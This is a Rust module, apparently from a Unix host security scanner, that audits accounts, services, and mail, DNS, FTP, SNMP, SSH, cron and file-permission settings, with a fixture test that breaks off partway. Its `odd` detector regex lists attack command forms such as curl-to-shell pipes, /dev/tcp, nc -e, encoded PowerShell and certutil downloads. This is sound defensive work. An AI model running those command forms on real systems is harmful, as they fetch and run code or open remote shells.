//! Further checks of a Unix system: accounts nobody uses, hidden things, old services, and the settings of
//! mail, DNS, FTP and SNMP servers. Everything is read under a root folder, so it can be tested anywhere.
use super::host::Checks;
use crate::model::{Confidence, Finding};
use std::collections::BTreeSet;
use std::path::Path;

pub fn read(root: &Path, p: &str) -> String {
    std::fs::read(root.join(p.trim_start_matches('/'))).map(|b| String::from_utf8_lossy(&b).into_owned()).unwrap_or_default()
}
/// The first of these files that exists: its path and its text.
pub fn first(root: &Path, list: &[&'static str]) -> Option<(&'static str, String)> {
    list.iter().find(|p| root.join(p.trim_start_matches('/')).is_file()).map(|p| (*p, read(root, p)))
}
pub fn lines(t: &str) -> impl Iterator<Item = &str> {
    t.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with(['#', ';']))
}
/// The files in a folder, by their path as this system calls it.
pub fn inside(root: &Path, folder: &str) -> Vec<String> {
    let mut l: Vec<String> = std::fs::read_dir(root.join(folder.trim_start_matches('/'))).into_iter().flatten().flatten().filter(|e| e.path().is_file()).map(|e| format!("{}/{}", folder.trim_end_matches('/'), e.file_name().to_string_lossy())).collect();
    l.sort();
    l
}
fn found(c: &mut Checks, rule: &'static str, place: &str, name: &str, evidence: impl Into<String>) {
    c.found.push(Finding::of(rule, place).param("name", name).evidence(evidence));
}

/// A command that fetches and runs something, hides what it does, or starts from a temporary folder.
pub fn odd(command: &str) -> bool {
    static R: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    R.get_or_init(|| {
        regex::Regex::new(concat!(
            r"(?i)(curl|wget)\b[^|;&]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|/dev/tcp/|\bnc(at)?\b[^|;]*\s-e\b|base64\s+(-d|--decode)|",
            r"(^|[;&|(]\s*|\bexec\w*=[-@+!]*|\b(ba|z|da)?sh\s+|\bpython3?\s+|\bperl\s+|\bnohup\s+)(/tmp|/var/tmp|/dev/shm)/\S+|",
            r"powershell[^|]*\s-e(nc?|ncodedcommand)?\s+[a-z0-9+/=]{20}|downloadstring|frombase64string|invoke-expression|\biex\b|",
            r"mshta(\.exe)?\W+(https?:|javascript:|vbscript:)|regsvr32[^|]*/i:https?:|rundll32[^|]*javascript:|bitsadmin[^|]*/transfer|certutil[^|]*-(urlcache|decode)|",
            r"\\(appdata\\local\\temp|windows\\temp|users\\public)\\[^|]*\.(exe|dll|bat|cmd|ps1|vbs|js|scr)\b|%te?mp%\\"
        ))
        .unwrap()
    })
    .is_match(command)
}

pub fn look(root: &Path, c: &mut Checks) {
    accounts(root, c);
    hidden(root, c);
    inetd(root, c);
    mail(root, c);
    dns(root, c);
    ftp(root, c);
    snmp(root, c);
    passwords(root, c);
    cron(root, c);
    ssh(root, c);
    groups(root, c);
    samba(root, c);
    #[cfg(unix)]
    modes(root, c);
}

fn shell(s: &str) -> bool {
    !s.is_empty() && !["nologin", "false", "sync", "shutdown", "halt"].iter().any(|n| s.ends_with(n))
}
/// Accounts of people: name, uid, home.
fn people(root: &Path) -> Vec<(String, u32, String)> {
    lines(&read(root, "/etc/passwd")).filter_map(|l| {
        let r: Vec<&str> = l.split(':').collect();
        let uid = r.get(2)?.parse().ok()?;
        ((1000..60000).contains(&uid) && shell(r.get(6)?)).then(|| (r[0].to_string(), uid, r[5].to_string()))
    }).collect()
}
fn accounts(root: &Path, c: &mut Checks) {
    let passwd = read(root, "/etc/passwd");
    if passwd.is_empty() { return }
    c.looked.extend(["host.account-needless", "host.home-missing"]);
    for l in lines(&passwd) {
        let n = l.split(':').next().unwrap_or("");
        if ["lp", "uucp", "nuucp"].contains(&n) { found(c, "host.account-needless", "/etc/passwd", n, l) }
    }
    // lastlog: one record of 292 bytes for every uid, beginning with the time.
    let last = std::fs::read(root.join("var/log/lastlog")).unwrap_or_default();
    let now = crate::util::now() / 1000;
    for (name, uid, home) in people(root) {
        if !root.join(home.trim_start_matches('/')).is_dir() { found(c, "host.home-missing", "/etc/passwd", &name, &home) }
        let at = uid as usize * 292;
        let seen = last.get(at..at + 4).map(|b| u32::from_le_bytes(b.try_into().unwrap()) as i64).unwrap_or(0);
        if seen > 0 && now - seen > 180 * 86400 { found(c, "host.account-needless", "/etc/passwd", &name, format!("{} days", (now - seen) / 86400)) }
    }
}

/// Who is an administrator by a group: `root` holds nobody else, the group for su and sudo few.
fn groups(root: &Path, c: &mut Checks) {
    let t = read(root, "/etc/group");
    if t.is_empty() { return }
    c.looked.insert("host.admin-group");
    for l in lines(&t) {
        let p: Vec<&str> = l.split(':').collect();
        let (Some(name), Some(who)) = (p.first(), p.get(3)) else { continue };
        let who: Vec<&str> = who.split(',').map(str::trim).filter(|w| !w.is_empty() && *w != "root").collect();
        if p.get(2) == Some(&"0") && !who.is_empty() || ["wheel", "sudo", "admin"].contains(name) && who.len() > 3 { found(c, "host.admin-group", "/etc/group", name, who.join("\n")) }
    }
}

fn samba(root: &Path, c: &mut Checks) {
    let p = "/etc/samba/smb.conf";
    let t = read(root, p);
    let yes = |v: &str| matches!(v.trim().to_lowercase().as_str(), "yes" | "true" | "1");
    let open: Vec<&str> = lines(&t).filter(|l| l.split_once('=').is_some_and(|(k, v)| match k.trim().to_lowercase().as_str() { "guest ok" | "public" | "guest only" => yes(v), "null passwords" => yes(v), _ => false })).collect();
    c.is("host.samba-guest", !open.is_empty(), p, |f| f.evidence(open.join("\n")));
}

fn hidden(root: &Path, c: &mut Checks) {
    let at = |p: &str| root.join(p.trim_start_matches('/'));
    if at("/dev").is_dir() {
        c.looked.insert("host.dev-file");
        let mut left = vec![("/dev".to_string(), 0)];
        while let Some((d, deep)) = left.pop() {
            for e in std::fs::read_dir(at(&d)).into_iter().flatten().flatten() {
                let p = format!("{d}/{}", e.file_name().to_string_lossy());
                let Ok(m) = e.path().symlink_metadata() else { continue };
                if m.is_dir() && deep < 4 && !["/dev/shm", "/dev/mqueue", "/dev/hugepages", "/dev/fd", "/dev/pts"].contains(&p.as_str()) { left.push((p, deep + 1)) } else if m.is_file() { found(c, "host.dev-file", &p, &p, format!("{} bytes", m.len())) }
            }
        }
    }
    c.looked.insert("host.hidden-odd");
    let temp = ["/tmp", "/var/tmp", "/dev/shm"];
    let mut places: Vec<String> = ["/", "/etc", "/usr", "/usr/bin", "/usr/sbin", "/usr/lib", "/var", "/root"].iter().chain(&temp).map(|p| p.to_string()).collect();
    places.extend(people(root).into_iter().map(|p| p.2));
    for d in places.iter().collect::<BTreeSet<_>>() {
        for e in std::fs::read_dir(at(d)).into_iter().flatten().flatten() {
            let name = e.file_name().to_string_lossy().into_owned();
            let Some(rest) = name.strip_prefix('.') else { continue };
            let odd_name = rest.starts_with('.') || rest.trim() != rest || rest.trim().is_empty() || rest.chars().any(char::is_control);
            let program = temp.contains(&d.as_str()) && e.path().is_file() && {
                let mut head = [0u8; 4];
                use std::io::Read;
                std::fs::File::open(e.path()).and_then(|mut f| f.read(&mut head)).is_ok() && (head == *b"\x7fELF" || head.starts_with(b"#!"))
            };
            if odd_name || program {
                let p = format!("{}/{name}", d.trim_end_matches('/'));
                c.found.push(Finding::of("host.hidden-odd", &p).param("name", format!("{p:?}").trim_matches('"')).confidence(Confidence::Medium));
            }
        }
    }
}

fn inetd(root: &Path, c: &mut Checks) {
    let mut on: Vec<(String, String)> = lines(&read(root, "/etc/inetd.conf")).filter_map(|l| Some((l.split_whitespace().next()?.to_string(), "/etc/inetd.conf".to_string()))).collect();
    for p in inside(root, "/etc/xinetd.d") {
        let t = read(root, &p);
        let off = lines(&t).any(|l| l.split_once('=').is_some_and(|(k, v)| k.trim() == "disable" && v.trim() == "yes"));
        let name = lines(&t).find_map(|l| l.strip_prefix("service ")).map(|n| n.trim().to_string());
        if let Some(n) = name.filter(|_| !off) { on.push((n, p.clone())) }
    }
    c.looked.insert("host.dos-service");
    for (n, p) in on {
        match n.as_str() {
            "echo" | "discard" | "daytime" | "chargen" => found(c, "host.dos-service", &p, &n, &n),
            // The names the standards know them by.
            _ => if let Some((unit, what)) = [("telnet", "Telnet"), ("shell", "rsh"), ("login", "rlogin"), ("exec", "rexec"), ("tftp", "TFTP"), ("talk", "talk"), ("ntalk", "talk"), ("finger", "finger"), ("ftp", "FTP")].iter().find(|x| x.0 == n) {
                let unit = match *unit { "shell" => "rsh", "login" => "rlogin", "exec" => "rexec", "ntalk" => "talk", "ftp" => "vsftpd", u => u };
                found(c, "host.service-risky", unit, what, format!("{p}: {n}"));
            },
        }
    }
}

/// Postfix writes one setting over several lines when the next begins with a space.
fn postfix(t: &str) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = vec![];
    for l in t.lines().filter(|l| !l.trim().is_empty() && !l.trim_start().starts_with('#')) {
        if l.starts_with([' ', '\t']) {
            if let Some(o) = out.last_mut() { o.1.push(' '); o.1.push_str(l.trim()) }
        } else if let Some((k, v)) = l.split_once('=') { out.push((k.trim().into(), v.trim().into())) }
    }
    out
}
fn mail(root: &Path, c: &mut Checks) {
    if first(root, &["/etc/postfix/main.cf", "/etc/mail/sendmail.cf", "/etc/sendmail.cf", "/etc/exim4/update-exim4.conf.conf"]).is_none() { c.looked.extend(["host.mail-relay", "host.mail-vrfy", "host.mail-users"]) }
    let everyone = |t: &str| t.split([',', ' ', ';', ':']).any(|a| matches!(a, "0.0.0.0/0" | "0.0.0.0" | "::/0" | "[::]/0" | "*"));
    let p = "/etc/postfix/main.cf";
    let t = read(root, p);
    if !t.is_empty() {
        let all = postfix(&t);
        // The last one counts.
        let get = |k: &str| all.iter().rev().find(|x| x.0 == k).map(|x| x.1.as_str());
        c.is("host.mail-vrfy", get("disable_vrfy_command") != Some("yes"), p, |f| f.evidence(format!("disable_vrfy_command = {}", get("disable_vrfy_command").unwrap_or("no"))));
        let nets = get("mynetworks").unwrap_or("");
        let guards: Vec<&str> = ["smtpd_relay_restrictions", "smtpd_recipient_restrictions"].iter().filter_map(|k| get(k)).collect();
        let unguarded = !guards.is_empty() && !guards.iter().any(|g| g.contains("_unauth_destination") || g.split([',', ' ']).any(|w| w == "reject"));
        c.is("host.mail-relay", nets.split([',', ' ']).any(|a| matches!(a, "0.0.0.0/0" | "::/0" | "[::]/0")) || unguarded, p, |f| f.evidence(format!("mynetworks = {nets}\nsmtpd_recipient_restrictions = {}", guards.join("; "))));
    }
    if let Some((p, t)) = first(root, &["/etc/mail/sendmail.cf", "/etc/sendmail.cf"]) {
        let privacy = lines(&t).find_map(|l| l.strip_prefix("O PrivacyOptions=")).unwrap_or("").to_lowercase();
        let has = |w: &str| privacy.contains(w);
        c.is("host.mail-users", !has("restrictqrun"), p, |f| f.evidence(format!("PrivacyOptions={privacy}")));
        c.is("host.mail-vrfy", !(has("goaway") || has("noexpn") && has("novrfy")), p, |f| f.evidence(format!("PrivacyOptions={privacy}")));
        c.is("host.mail-relay", !lines(&t).any(|l| l.contains("Relaying denied")), p, |f| f);
    }
    if let Some((p, t)) = first(root, &["/etc/exim4/update-exim4.conf.conf"]) {
        let nets = lines(&t).find_map(|l| l.strip_prefix("dc_relay_nets=")).unwrap_or("").trim_matches(['\'', '"']);
        c.is("host.mail-relay", everyone(nets), p, |f| f.evidence(format!("dc_relay_nets={nets}")));
    }
}

/// Settings written with braces and semicolons (BIND): each block with its name and what is directly in it.
struct Block { head: String, body: String }
fn without_comments(t: &str) -> String {
    static R: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    R.get_or_init(|| regex::Regex::new(r"(?s)/\*.*?\*/|//[^\n]*|#[^\n]*").unwrap()).replace_all(t, " ").into_owned()
}
fn blocks(t: &str) -> Vec<Block> {
    let (mut out, mut depth, mut from, mut open) = (vec![], 0usize, 0usize, 0usize);
    let mut head = String::new();
    for (i, ch) in t.char_indices() {
        match ch {
            '{' => { if depth == 0 { head = t[from..i].trim().to_string(); open = i + 1 } depth += 1 }
            '}' => { depth = depth.saturating_sub(1); if depth == 0 { out.push(Block { head: std::mem::take(&mut head), body: t[open..i.max(open)].to_string() }); from = i + 1 } }
            ';' if depth == 0 => from = i + 1,
            _ => {}
        }
    }
    out
}
fn dns(root: &Path, c: &mut Checks) {
    let Some((p, main)) = first(root, &["/etc/named.conf", "/etc/bind/named.conf", "/etc/namedb/named.conf", "/usr/local/etc/namedb/named.conf"]) else { c.looked.extend(["host.dns-transfer", "host.dns-update"]); return };
    let mut text = without_comments(&main);
    static INCLUDE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let include = INCLUDE.get_or_init(|| regex::Regex::new(r#"include\s+"([^"]+)"\s*;"#).unwrap());
    for _ in 0..5 {
        let next = include.replace_all(&text, |m: &regex::Captures| without_comments(&read(root, &m[1]))).into_owned();
        if next == text { break }
        text = next;
    }
    c.looked.extend(["host.dns-transfer", "host.dns-update"]);
    let all = blocks(&text);
    let mut zones: Vec<&Block> = all.iter().collect();
    let views: Vec<Block> = all.iter().filter(|b| b.head.starts_with("view")).flat_map(|b| blocks(&b.body)).collect();
    zones.extend(&views);
    let list = |b: &str, k: &str| blocks(b).into_iter().find(|x| x.head.split_whitespace().next() == Some(k)).map(|x| x.body);
    let options = all.iter().find(|b| b.head == "options").map(|b| b.body.as_str()).unwrap_or("");
    let any = |t: &str| t.split(';').any(|w| w.trim() == "any");
    for z in zones.iter().filter(|b| b.head.starts_with("zone")) {
        let name = z.head.split('"').nth(1).unwrap_or("");
        let kind = z.body.split(';').find_map(|s| s.trim().strip_prefix("type ")).unwrap_or("").trim().to_string();
        if !["master", "primary", "slave", "secondary"].contains(&kind.as_str()) || ["localhost", "0.in-addr.arpa", "127.in-addr.arpa", "255.in-addr.arpa", "."].contains(&name) || name.ends_with("ip6.arpa") && name.starts_with("1.0.0.0") { continue }
        let transfer = list(&z.body, "allow-transfer").or_else(|| list(options, "allow-transfer"));
        if transfer.as_deref().is_none_or(any) { found(c, "host.dns-transfer", p, name, format!("allow-transfer {{{}}}", transfer.unwrap_or(" - ".into()))) }
        if let Some(u) = list(&z.body, "allow-update").or_else(|| list(options, "allow-update")).filter(|u| any(u)) { found(c, "host.dns-update", p, name, format!("allow-update {{{u}}}")) }
    }
}

fn ftp(root: &Path, c: &mut Checks) {
    // Without a server there is nothing to open.
    if first(root, &["/etc/vsftpd/vsftpd.conf", "/etc/vsftpd.conf", "/etc/proftpd.conf", "/etc/proftpd/proftpd.conf"]).is_none() {
        c.looked.extend(["host.ftp-anonymous", "host.ftp-banner", "host.ftp-access", "host.ftp-root"]);
        return;
    }
    let users = first(root, &["/etc/vsftpd/ftpusers", "/etc/ftpusers", "/etc/ftpd/ftpusers", "/etc/vsftpd.ftpusers"]);
    let barred = users.as_ref().is_some_and(|(_, t)| lines(t).any(|l| l == "root"));
    if let Some((p, t)) = first(root, &["/etc/vsftpd/vsftpd.conf", "/etc/vsftpd.conf"]) {
        let get = |k: &str| lines(&t).filter_map(|l| l.split_once('=')).filter(|(n, _)| n.trim() == k).map(|(_, v)| v.trim().to_string()).last();
        let yes = |k: &str| get(k).is_some_and(|v| v.eq_ignore_ascii_case("yes"));
        c.is("host.ftp-anonymous", yes("anonymous_enable"), p, |f| f.evidence("anonymous_enable=YES"));
        c.is("host.ftp-banner", get("ftpd_banner").is_none() && get("banner_file").is_none(), p, |f| f);
        let anonymous = yes("anonymous_enable");
        c.is("host.ftp-access", anonymous || !yes("tcp_wrappers") && !yes("userlist_enable"), p, |f| f.evidence(if anonymous { "anonymous_enable=YES" } else { "userlist_enable, tcp_wrappers: NO" }));
        c.is("host.ftp-root", yes("local_enable") && !barred, users.as_ref().map_or(p, |u| u.0), |f| f);
    }
    if let Some((p, t)) = first(root, &["/etc/proftpd.conf", "/etc/proftpd/proftpd.conf"]) {
        let get = |k: &str| lines(&t).filter_map(|l| l.split_once(char::is_whitespace)).find(|(n, _)| n.eq_ignore_ascii_case(k)).map(|(_, v)| v.trim().to_lowercase());
        c.is("host.ftp-anonymous", lines(&t).any(|l| l.to_lowercase().starts_with("<anonymous")), p, |f| f.evidence("<Anonymous>"));
        c.is("host.ftp-banner", !get("ServerIdent").is_some_and(|v| v.starts_with("off") || v.contains('"')), p, |f| f);
        c.is("host.ftp-access", !t.to_lowercase().contains("<limit login>") || lines(&t).any(|l| l.to_lowercase().starts_with("<anonymous")), p, |f| f);
        c.is("host.ftp-root", get("RootLogin").as_deref() == Some("on") || get("UseFtpUsers").as_deref() == Some("off") || users.is_some() && !barred, p, |f| f.evidence(format!("RootLogin {}", get("RootLogin").unwrap_or("-".into()))));
    }
}

/// Not a name everybody tries, and letters and digits in 10 or with signs in 8 characters.
pub fn good_community(n: &str) -> bool {
    let (l, d, s) = (n.chars().any(char::is_alphabetic), n.chars().any(|c| c.is_ascii_digit()), n.chars().any(|c| !c.is_alphanumeric()));
    let low = n.to_lowercase();
    !["public", "private"].iter().any(|w| low.contains(w)) && l && d && (n.chars().count() >= 10 || s && n.chars().count() >= 8)
}
fn snmp(root: &Path, c: &mut Checks) {
    let p = "/etc/snmp/snmpd.conf";
    if !root.join("etc/snmp/snmpd.conf").exists() { c.looked.extend(["host.snmp-access", "host.snmp-old", "host.snmp-weak", "host.snmp-public"]) }
    let t = read(root, p);
    if t.is_empty() { return }
    // The name of the community: versions 1 and 2c have nothing better, and send it in the open.
    let names: Vec<&str> = lines(&t).filter_map(|l| {
        let w: Vec<&str> = l.split_whitespace().collect();
        match w[0] { "rocommunity" | "rwcommunity" | "rocommunity6" | "rwcommunity6" => w.get(1).copied(), "com2sec" | "com2sec6" => w.last().copied().filter(|_| w.len() > 3), _ => None }
    }).collect();
    c.is("host.snmp-old", !names.is_empty(), p, |f| f.evidence("SNMP v1, v2c"));
    let weak: Vec<String> = names.iter().filter(|n| !good_community(n)).map(|n| crate::util::mask(n)).collect();
    c.is("host.snmp-weak", !weak.is_empty(), p, |f| f.evidence(weak.join("\n")));
    let open: Vec<&str> = lines(&t).filter(|l| {
        let w: Vec<&str> = l.split_whitespace().collect();
        let wide = |s: Option<&&str>| s.is_none_or(|s| ["default", "0.0.0.0/0", "0.0.0.0", "::/0"].contains(s));
        match w[0] { "rocommunity" | "rwcommunity" | "rocommunity6" | "rwcommunity6" => wide(w.get(2)), "com2sec" | "com2sec6" => wide(w.get(if w.get(1) == Some(&"-Cn") { 4 } else { 2 })), _ => false }
    }).collect();
    c.is("host.snmp-access", !open.is_empty(), p, |f| f.evidence(open.iter().map(|l| l.split_whitespace().next().unwrap_or("").to_string() + " ****").collect::<Vec<_>>().join("\n")));
}

fn passwords(root: &Path, c: &mut Checks) {
    let p = "/etc/login.defs";
    let t = read(root, p);
    if !t.is_empty() {
        let most: i64 = lines(&t).find_map(|l| l.strip_prefix("PASS_MAX_DAYS")).and_then(|v| v.trim().parse().ok()).unwrap_or(99999);
        c.is("host.password-age", most > 90 || most <= 0, p, |f| f.param("value", format!("PASS_MAX_DAYS {most}")));
    }
    let pam: String = ["common-password", "system-auth", "password-auth"].iter().map(|n| read(root, &format!("/etc/pam.d/{n}")) + "\n").collect();
    if !pam.trim().is_empty() {
        // How many are remembered: with the module, in its file, or 10 when nobody says.
        let conf = read(root, "/etc/security/pwhistory.conf");
        let number = |t: &str| t.split("remember").nth(1).and_then(|r| r.trim_start_matches([' ', '=']).split(|c: char| !c.is_ascii_digit()).next()?.parse::<i64>().ok());
        let kept = lines(&pam).find_map(number).or_else(|| lines(&pam).any(|l| l.contains("pam_pwhistory")).then(|| lines(&conf).find_map(number).unwrap_or(10))).unwrap_or(0);
        c.is("host.password-history", kept < 4, "/etc/pam.d", |f| f.evidence(format!("remember = {kept}")));
    }
}

fn cron(root: &Path, c: &mut Checks) {
    c.looked.insert("host.cron-odd");
    let mut files = vec!["/etc/crontab".to_string(), "/etc/rc.local".into(), "/etc/anacrontab".into()];
    for d in ["/etc/cron.d", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly", "/var/spool/cron", "/var/spool/cron/crontabs", "/etc/systemd/system"] { files.extend(inside(root, d)) }
    for p in files {
        let t = read(root, &p);
        let unit = p.starts_with("/etc/systemd/");
        let table = p == "/etc/crontab" || p == "/etc/anacrontab" || p.starts_with("/etc/cron.d/");
        // When and as whom comes before the command.
        let command = |l: &str| {
            let skip = if l.starts_with('@') { 1 } else if l.starts_with(|c: char| c.is_ascii_digit() || c == '*') { 5 } else { return l.to_string() };
            l.split_whitespace().skip(skip + usize::from(table)).collect::<Vec<_>>().join(" ")
        };
        let bad = lines(&t).filter(|l| !unit || l.starts_with("Exec")).find(|l| odd(&command(l)));
        if let Some(l) = bad { c.found.push(Finding::of("host.cron-odd", &p).param("name", &p).evidence(l).confidence(Confidence::Medium)) }
    }
}

fn ssh(root: &Path, c: &mut Checks) {
    let mut t: String = inside(root, "/etc/ssh/sshd_config.d").iter().map(|p| read(root, p) + "\n").collect();
    t.push_str(&read(root, "/etc/ssh/sshd_config"));
    if t.trim().is_empty() { return }
    let get = |k: &str| lines(&t).take_while(|l| !l.to_lowercase().starts_with("match ")).filter_map(|l| l.split_once([' ', '\t', '='])).find(|(n, _)| n.eq_ignore_ascii_case(k)).map(|(_, v)| v.trim().to_lowercase());
    let mut weak = vec![];
    if let Some(n) = get("MaxAuthTries").filter(|n| n.parse::<u32>().is_ok_and(|n| n > 4)) { weak.push(format!("MaxAuthTries {n}")) }
    for k in ["X11Forwarding", "PermitUserEnvironment", "HostbasedAuthentication", "GatewayPorts"] { if get(k).as_deref() == Some("yes") { weak.push(format!("{k} yes")) } }
    if get("IgnoreRhosts").as_deref() == Some("no") { weak.push("IgnoreRhosts no".into()) }
    if get("Protocol").is_some_and(|p| p.contains('1')) { weak.push("Protocol 1".into()) }
    for (k, bad) in [("Ciphers", &["-cbc", "arcfour", "3des", "blowfish"][..]), ("MACs", &["hmac-md5", "hmac-sha1", "umac-64", "-96"]), ("KexAlgorithms", &["group1-sha1", "group14-sha1", "group-exchange-sha1"])] {
        if let Some(v) = get(k).filter(|v| !v.starts_with('-')) { weak.extend(v.trim_start_matches(['+', '^']).split(',').filter(|a| bad.iter().any(|b| a.contains(b))).map(String::from)) }
    }
    c.is("host.ssh-settings", !weak.is_empty(), "/etc/ssh/sshd_config", |f| f.param("list", weak.join(", ")).evidence(weak.join("\n")));
}

/// What only the rights of files tell.
#[cfg(unix)]
fn modes(root: &Path, c: &mut Checks) {
    use std::os::unix::fs::MetadataExt;
    let mode = |p: &str| std::fs::metadata(root.join(p.trim_start_matches('/'))).map(|m| m.mode() & 0o7777).ok();
    if let Some(m) = mode("/usr/sbin/postsuper") { c.is("host.mail-users", m & 0o001 != 0, "/usr/sbin/postsuper", |f| f.evidence(format!("mode {m:04o}"))) }
    let owner = |p: &str| std::fs::metadata(root.join(p.trim_start_matches('/'))).map(|m| m.uid()).ok();
    c.looked.extend(["host.key-readable", "host.path-writable", "host.home-access", "host.env-file", "host.cron-access", "host.web-password-file"]);
    // A home belongs to its account, and nobody else writes there or into the files read at every login.
    for (name, uid, home) in people(root).into_iter().chain([("root".to_string(), 0, "/root".to_string())]) {
        let Some(m) = mode(&home) else { continue };
        if owner(&home) != Some(uid) || m & 0o002 != 0 { found(c, "host.home-access", &home, &home, format!("{name}: mode {m:04o}, uid {}", owner(&home).unwrap_or(0))) }
        for f in [".profile", ".bash_profile", ".bashrc", ".bash_login", ".bash_logout", ".kshrc", ".cshrc", ".login", ".zshrc", ".zprofile", ".exrc", ".netrc"] {
            let p = format!("{}/{f}", home.trim_end_matches('/'));
            let Some(m) = mode(&p) else { continue };
            if m & 0o022 != 0 || owner(&p).is_some_and(|u| u != 0 && u != uid) { found(c, "host.env-file", &p, &p, format!("mode {m:04o}, uid {}", owner(&p).unwrap_or(0))) }
        }
    }
    let open: Vec<String> = ["/usr/bin/crontab", "/usr/bin/at"].iter().filter_map(|p| mode(p).filter(|m| m & 0o001 != 0).map(|m| format!("{p}: mode {m:04o}")))
        .chain(["/etc/crontab", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly", "/etc/cron.d", "/var/spool/cron", "/var/spool/cron/crontabs", "/var/spool/at"].iter().flat_map(|d| if d.ends_with("tab") { vec![d.to_string()] } else { inside(root, d) }).filter_map(|p| mode(&p).filter(|m| m & 0o137 & !0o110 != 0 || p == "/etc/crontab" && m & !0o640 != 0).map(|m| format!("{p}: mode {m:04o}")))).collect();
    if !open.is_empty() { c.found.push(Finding::of("host.cron-access", "cron").param("count", open.len()).evidence(open.join("\n"))) }
    let mut kept: Vec<String> = ["/etc/httpd/conf/.htpasswd", "/etc/httpd/.htpasswd", "/etc/apache2/.htpasswd", "/etc/nginx/.htpasswd", "/usr/local/apache2/conf/.htpasswd"].iter().map(|p| p.to_string()).collect();
    for up in ["/opt", "/etc", "/var/lib", "/usr/share", "/usr/local"] {
        for e in std::fs::read_dir(root.join(&up[1..])).into_iter().flatten().flatten().filter(|e| e.file_name().to_string_lossy().contains("tomcat")) { kept.extend(["conf/tomcat-users.xml", "tomcat-users.xml"].map(|f| format!("{up}/{}/{f}", e.file_name().to_string_lossy()))) }
    }
    for p in kept { if let Some(m) = mode(&p).filter(|m| m & 0o077 != 0) { found(c, "host.web-password-file", &p, &p, format!("mode {m:04o}")) } }
    // The files of the log folder: written by root, read by others at most.
    let mut logs: Vec<String> = vec![];
    for d in ["/var/log"].iter().map(|d| d.to_string()).chain(std::fs::read_dir(root.join("var/log")).into_iter().flatten().flatten().filter(|e| e.path().is_dir()).map(|e| format!("/var/log/{}", e.file_name().to_string_lossy()))) {
        logs.extend(inside(root, &d).into_iter().filter_map(|p| { let (m, u) = (mode(&p)?, owner(&p)?); (m & !0o644 != 0 || u != 0).then(|| format!("{p}: mode {m:04o}, uid {u}")) }));
    }
    c.is("host.log-files", !logs.is_empty(), "/var/log", |f| f.param("count", logs.len()).evidence(logs.iter().take(100).cloned().collect::<Vec<_>>().join("\n")));
    for h in people(root).into_iter().map(|p| p.2).chain(["/root".to_string()]) {
        for p in inside(root, &format!("{h}/.ssh")) {
            if read(root, &p).contains("PRIVATE KEY-----") && mode(&p).is_some_and(|m| m & 0o077 != 0) { found(c, "host.key-readable", &p, &p, format!("mode {:04o}", mode(&p).unwrap_or(0))) }
        }
    }
    for d in ["/usr/local/sbin", "/usr/local/bin", "/usr/sbin", "/usr/bin", "/sbin", "/bin"] {
        if mode(d).is_some_and(|m| m & 0o002 != 0) { found(c, "host.path-writable", d, d, format!("mode {:04o}", mode(d).unwrap_or(0))) }
    }
}

/// Databases and web servers of which every process belongs to the administrator (`ps -eo user=,args=`).
#[cfg(any(unix, test))]
pub fn processes(list: &str, c: &mut Checks) {
    c.looked.extend(["host.db-as-admin", "host.web-as-admin"]);
    let mut seen: std::collections::BTreeMap<(&'static str, &str), bool> = Default::default();
    for l in list.lines() {
        let Some((user, args)) = l.trim().split_once(char::is_whitespace) else { continue };
        let program = args.trim().split(' ').next().unwrap_or("").rsplit('/').next().unwrap_or("").trim_end_matches(':');
        let tomcat = args.contains("org.apache.catalina.startup");
        let rule = match program {
            "mysqld" | "mariadbd" | "postgres" | "mongod" | "redis-server" | "oracle" | "couchdb" | "influxd" | "memcached" | "sqlservr" | "clickhouse-server" => "host.db-as-admin",
            "nginx" | "httpd" | "apache2" | "lighttpd" | "caddy" => "host.web-as-admin",
            _ if tomcat => "host.web-as-admin",
            _ => continue,
        };
        *seen.entry((rule, if tomcat { "Tomcat" } else { program })).or_insert(true) &= user == "root";
    }
    for ((rule, name), root) in seen { if root { found(c, rule, name, name, "root") } }
}

#[cfg(test)]
mod tests {
    use super::*;
    fn put(d: &Path, p: &str, t: impl AsRef<[u8]>) {
        let f = d.join(p);
        std::fs::create_dir_all(f.parent().unwrap()).unwrap();
        std::fs::write(f, t).unwrap();
    }
    fn rules(c: &Checks) -> BTreeSet<&str> {
        c.found.iter().map(|f| f.rule.as_str()).collect()
    }

    #[test]
    fn a_neglected_server() {
        let t = tempfile::tempdir().unwrap();
        let d = t.path();
        put(d, "etc/passwd", "root:x:0:0::/root:/bin/bash\nlp:x:7:7::/:/sbin/nologin\ngone:x:1001:1001::/home/gone:/bin/sh\nold:x:1002:1002::/home/old:/bin/sh\n");
        put(d, "home/old/x", "");
        let mut last = vec![0u8; 292 * 1003];
        last[292 * 1002..292 * 1002 + 4].copy_from_slice(&1_500_000_000u32.to_le_bytes());
        put(d, "var/log/lastlog", last);
        put(d, "dev/.x/notes", "a");
        put(d, "tmp/.run", "#!/bin/sh\n");
        put(d, "etc/inetd.conf", "echo stream tcp nowait root internal\ntelnet stream tcp nowait root /usr/sbin/in.telnetd\n");
        put(d, "etc/xinetd.d/chargen", "service chargen\n{\n disable = no\n}\n");
        put(d, "etc/xinetd.d/daytime", "service daytime\n{\n disable = yes\n}\n");
        put(d, "etc/postfix/main.cf", "mynetworks = 127.0.0.0/8\n  0.0.0.0/0\n");
        put(d, "etc/mail/sendmail.cf", "O PrivacyOptions=authwarnings\n");
        put(d, "etc/named.conf", "options { directory \"/x\"; };\n// a\nzone \"a.kr\" IN { type master; file \"a\"; allow-update { any; }; };\nzone \"b.kr\" { type master; allow-transfer { 10.0.0.2; }; };\n");
        put(d, "etc/vsftpd.conf", "anonymous_enable=YES\nlocal_enable=YES\n");
        put(d, "etc/proftpd.conf", "RootLogin on\n");
        put(d, "etc/snmp/snmpd.conf", "rocommunity secret\n");
        put(d, "etc/login.defs", "PASS_MAX_DAYS\t99999\n");
        put(d, "etc/pam.d/common-password", "password required pam_unix.so\n");
        put(d, "etc/group", "root:x:0:old\nwheel:x:10:a,b\n");
        put(d, "etc/samba/smb.conf", "[pub]\n guest ok = yes\n");
        put(d, "etc/cron.d/x", "*/5 * * * * root /var/tmp/x\n");
        put(d, "etc/ssh/sshd_config", "X11Forwarding yes\nCiphers aes256-ctr,aes128-cbc\n");
